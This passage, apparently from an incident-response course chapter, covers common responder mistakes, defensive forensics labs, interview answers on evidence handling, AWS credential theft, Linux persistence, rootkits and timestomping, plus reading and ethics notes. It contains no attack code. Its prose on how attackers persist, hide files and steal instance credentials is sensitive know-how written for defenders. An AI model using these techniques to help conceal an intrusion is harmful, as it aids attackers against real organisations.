| Session revocation + IMDSv2 + source-VPC conditions | cloud identity | reuse of stolen instance creds | creds stolen and used from inside the VPC |
| Immutable, isolated backups + restore drills | recovery | ransomware destroying recovery | data-theft extortion (backups don't un-leak data) |
| Evidence procedures + chain of custody | legal | inadmissible or disputed evidence | slow collection while evidence decays |
| Blameless postmortems + tracked actions | learning | repeating the same incident | unfunded action items |

## Common mistakes engineers make

1. **Powering off or reimaging first.** It destroys memory and disk evidence and often misses persistence, so the attacker returns.
2. **Whack-a-mole containment.** Rotating one credential at a time while the attacker watches and adapts.
3. **Grepping for the IOC instead of pivoting.** An IP from the alert is a starting point, not the scope (lab 17b).
4. **Ignoring failed calls.** `AccessDenied` events show what the attacker wants next.
5. **Assuming "persistence = cron"** (lab 17a). Checking only the locations you know, on the live, possibly rootkitted, system.
6. **Discussing the incident in channels the attacker can read** after identity compromise.
7. **Engineers speculating in writing** ("we got hacked because X didn't patch"). It's discoverable, often wrong, and blames people.
8. **Starting regulatory clocks too late.** "Awareness" is not "certainty".
9. **Deleting instead of deactivating** keys and users, losing evidence and reversibility.
10. **Restoring onto the compromised network**, or from backups the attacker could reach.
11. **Not snapshotting before termination.** ASG "healing" or a well-meaning teammate terminates the only evidence.
12. **Never exercising the plan**, so the first test is the real incident.

## Labs

| Lab | What you do | Difficulty | Time |
|---|---|---|---|
| [17a — Linux persistence hunter](labs/persistence-hunter/LAB.md) | hunt 8 planted persistence mechanisms in a fake root filesystem; naive cron-only hunter vs baseline + heuristics hunter with zero FPs | ★★☆☆ | 60–90 min |
| [17b — CloudTrail investigation](labs/cloudtrail-investigation/LAB.md) | reconstruct an SSRF → stolen instance creds → S3 exfil breach: keys, IPs, objects, intent, containment | ★★★☆ | 90–120 min |
| [17c — Ransomware tabletop](labs/tabletop-ransomware/LAB.md) | run an 11-inject tabletop; grade a weak and a robust runbook against it | ★★☆☆ | 90 min – 3 h |
| [17d — macOS persistence auditor (bonus)](labs/macos-persistence-auditor/LAB.md) | audit a fake Mac for 6 planted implants (masquerading LaunchAgents/Daemons, rc-file droppers, cron, unsigned login items); naive vs robust auditor; then run it read-only on your own Mac | ★★☆☆ | 60–90 min |

Run all: `bash scripts/test-labs.sh 17`. Mapping: "vulnerable" = weak hunter, investigation or plan. "Patched" = robust. "Exploit" = the attacker's artefacts or scenario. The exploit "succeeds" when attacker activity survives or goes unaccounted for.

## Interview questions

<details><summary>1. Walk me through the first hour of a suspected breach.</summary>

Confirm it's real (context, related alerts). Declare severity and appoint an IC, scribe and decision log. Quick scoping: the same IOC elsewhere, the identity's other activity, lateral movement. Preserve volatile evidence on key hosts (memory, network state) before changes. Decide on the containment strategy: immediate if damage is active, otherwise quiet scoping first. Bring in legal early for privilege and clocks. Set a comms cadence, and switch to OOB if identity is compromised. Don't power off, don't speculate in writing, don't rotate credentials piecemeal.
</details>

<details><summary>2. What is the order of volatility and why does it matter?</summary>

RFC 3227: registers/cache → memory → network state → processes → temp filesystems → disk → remote logs → backups. Collect the most volatile first, because your own actions (and time) destroy it. A reboot loses memory: injected code, keys, sockets, fileless malware. Isolation preserves it while stopping the spread.
</details>

<details><summary>3. Containment vs eradication — how do you decide when to act?</summary>

Weigh the ongoing damage against the scoping completeness. Active destruction or regulated-data exfil means contain now and accept the tip-off. A stealthy actor with no active damage means scope quietly, then do a coordinated eradication cutover. Eradicating piecemeal lets the attacker adapt and re-persist. The principle is "contain fast, eradicate once". The IC decides, and documents the decision.
</details>

<details><summary>4. Explain chain of custody. What goes on the form?</summary>

It's a documented, unbroken record of who handled each evidence item, from acquisition to the courtroom, proving it wasn't altered. The form holds: ID, description, source, collector, UTC acquisition time and method, cryptographic hash, storage location and access controls, and every transfer (who, when, why). Work on verified copies, mount read-only, and re-hash after analysis.
</details>

<details><summary>5. How would you investigate stolen AWS instance-role credentials?</summary>

Find `AssumedRole` sessions whose session name is an instance ID, used from non-AWS IPs without a VPC endpoint (the GuardDuty InstanceCredentialExfiltration idea). Pivot: keys ↔ IPs to a fixed point. Include data events and failures. Scope objects read with bytes, and denied attempts for intent. Identify the source instance and the theft path (SSRF + IMDSv1). Contain: revoke role sessions via `aws:TokenIssueTime`, snapshot and capture memory, enforce IMDSv2, add source-VPC condition keys, fix the SSRF. Check for persistence the attacker created (users, keys, trust policies).
</details>

<details><summary>6. You deleted the attacker's IAM user's access key. Are they out?</summary>

Not necessarily. Temporary STS credentials already minted with that key (`GetSessionToken`, `AssumeRole`) stay valid until expiry, so revoke role sessions. Check for other keys, console passwords (`CreateLoginProfile`), new users or roles, modified trust policies, added IdPs and OAuth apps, plus EC2 user data and Lambda backdoors. Also, deactivate rather than delete first, to preserve evidence and reversibility.
</details>

<details><summary>7. Name Linux persistence locations you'd check and how you'd avoid false positives.</summary>

cron (all locations including `cron.d` and spool), systemd units and timers (system and user), `authorized_keys` for all users including `command=` options, `/etc/ld.so.preload`, shell rc and profile files, rc.local/init.d, PAM modules, sudoers.d, UID-0 accounts, kernel modules/eBPF, udev rules, web shells. Avoid FPs by comparing against a golden-image baseline (hashes, key fingerprints, package ownership via `dpkg -V`/`rpm -Va`) and applying content heuristics only to user-editable files. Fleet stack-counting surfaces rare artifacts.
</details>

<details><summary>8. How can a rootkit fool your live response, and how do you counter it?</summary>

A userland rootkit (`ld.so.preload` hooking `readdir`, `open`, etc.) hides files, processes and sockets from dynamically linked tools. Kernel rootkits hide from everything on the host. Counter with statically linked trusted tools, cross-view diffs (`/proc` vs `ps`, `kill -0` brute force), memory forensics (`psscan` vs `pslist`, `check_syscall`), and analysing a disk image mounted on a clean machine. Differences between views are themselves findings.
</details>

<details><summary>9. What is timestomping and how do you detect it on NTFS and ext4?</summary>

Altering file timestamps to blend in (T1070.006). On NTFS, `$STANDARD_INFORMATION` is user-settable but `$FILE_NAME` isn't, so `$SI` < `$FN`, or zeroed sub-second values, are indicators, and `$UsnJrnl` records the changes. On ext4, `touch` can set atime and mtime but ctime is set by the kernel, so an old mtime with a ctime inside the incident window indicates backdating.
</details>

<details><summary>10. What does Volatility do, conceptually?</summary>

It parses a raw memory image using OS symbol tables to rebuild kernel structures: it finds the DTB to translate addresses, walks process lists, VMAs, file descriptors and sockets, and scans for structure signatures. Cross-view analysis (list walking vs pool/signature scanning) finds unlinked or hidden objects. Plugins also extract command lines, network connections, injected code (`malfind`), modules and bash history from heap memory.
</details>

<details><summary>11. When does the GDPR 72-hour clock start, and what if you don't have all the facts?</summary>

At "awareness": a reasonable degree of certainty that a personal-data breach occurred, not at the end of the investigation. You can notify in phases, providing information as it becomes available, and you must document breaches even when you don't notify. Individuals must be notified without undue delay if there's high risk to them.
</details>

<details><summary>12. Should a company pay a ransom? How would you structure that decision?</summary>

The default position is no: there's no guarantee of decryption or data deletion, it funds crime, and it marks you as a payer. Treat any exception as a decision for named executives (CEO with GC and CFO), made after sanctions screening (paying a sanctioned group can be illegal), consultation with the insurer and counsel, and law-enforcement notification, and only if restore is infeasible within the maximum tolerable downtime. Negotiation goes through a professional, and everything is logged. Engineers should make sure the decision is never forced, by having immutable backups and tested restores.
</details>

<details><summary>13. What makes a postmortem "blameless," and why does it matter for security?</summary>

It focuses on the conditions (systems, incentives, information) that made the failure possible rather than on individual fault. It assumes people acted reasonably given what they knew. In security, blame makes people hide clicks and mistakes, which lengthens dwell time. Outputs are systemic, owned, tracked action items and new detections.
</details>

<details><summary>14. How do you design a good tabletop exercise?</summary>

Start from objectives. Use a realistic scenario from your threat model. Write a timed inject schedule that forces decisions and escalates pressure, with facilitator prompts and expected decisions. Include executive, legal and comms participants. Set no-fault ground rules, add curveballs (the missing IC, the compromised chat), run a hot wash, and write an after-action report with owners. Run it quarterly with new injects.
</details>

<details><summary>15. How do you snapshot and isolate an EC2 instance without destroying evidence?</summary>

Tag it, enable termination protection, and disable delete-on-termination. Capture memory via SSM before anything else. Snapshot all EBS volumes and copy them to a forensic account. Swap to a quarantine security group, keeping in mind that established connections may persist under connection tracking. Revoke or detach the role, and remove the instance from the ASG and load balancer so it isn't "healed" away. Analyse only copies.
</details>

<details><summary>16. What metrics would you report for an IR program?</summary>

Dwell time, MTTD, MTTA, MTTC, MTTR; % of incidents detected internally vs externally; % with complete timelines; action-item closure rate and age; tabletop frequency and findings closed; detection coverage of the TTPs seen in incidents. Trends matter more than absolutes.
</details>

## Further reading

- NIST SP 800-61 Rev. 2 and Rev. 3, *Computer Security Incident Handling Guide / Incident Response Recommendations*: <https://csrc.nist.gov/pubs/sp/800/61/r3/final>
- NIST SP 800-86, *Guide to Integrating Forensic Techniques into Incident Response*
- RFC 3227, *Guidelines for Evidence Collection and Archiving*
- SANS FOR508 / FOR572 posters: "Hunt Evil", "Linux Forensics" artifact cheat sheets
- Volatility 3 documentation: <https://volatility3.readthedocs.io/> · *The Art of Memory Forensics* (Ligh, Case, Levy, Walters)
- plaso / log2timeline: <https://plaso.readthedocs.io/> · Timesketch: <https://timesketch.org/>
- Brian Carrier, *File System Forensic Analysis*
- AWS Security Incident Response Guide: <https://docs.aws.amazon.com/whitepapers/latest/aws-security-incident-response-guide/>
- AWS: "Revoking IAM role temporary security credentials"; GuardDuty `InstanceCredentialExfiltration` finding types
- CISA #StopRansomware Guide and CISA tabletop exercise packages (CTEPs)
- Google SRE Book, "Managing Incidents" and "Postmortem Culture"; PagerDuty Incident Response docs (<https://response.pagerduty.com/>)
- MITRE ATT&CK Persistence tactic (TA0003) and Linux technique pages
- EDPB Guidelines 9/2022 on personal data breach notification under GDPR

## Ethics & legal note

Incident response touches personal data, employee activity and potential criminal evidence. Act within your authority and your organisation's policies, involve legal counsel early, minimise access to sensitive data, and preserve evidence faithfully. Never "hack back" against attacker infrastructure: it's illegal in most jurisdictions and can harm innocent third parties whose systems the attacker is using. All labs here run on synthetic, offline data.
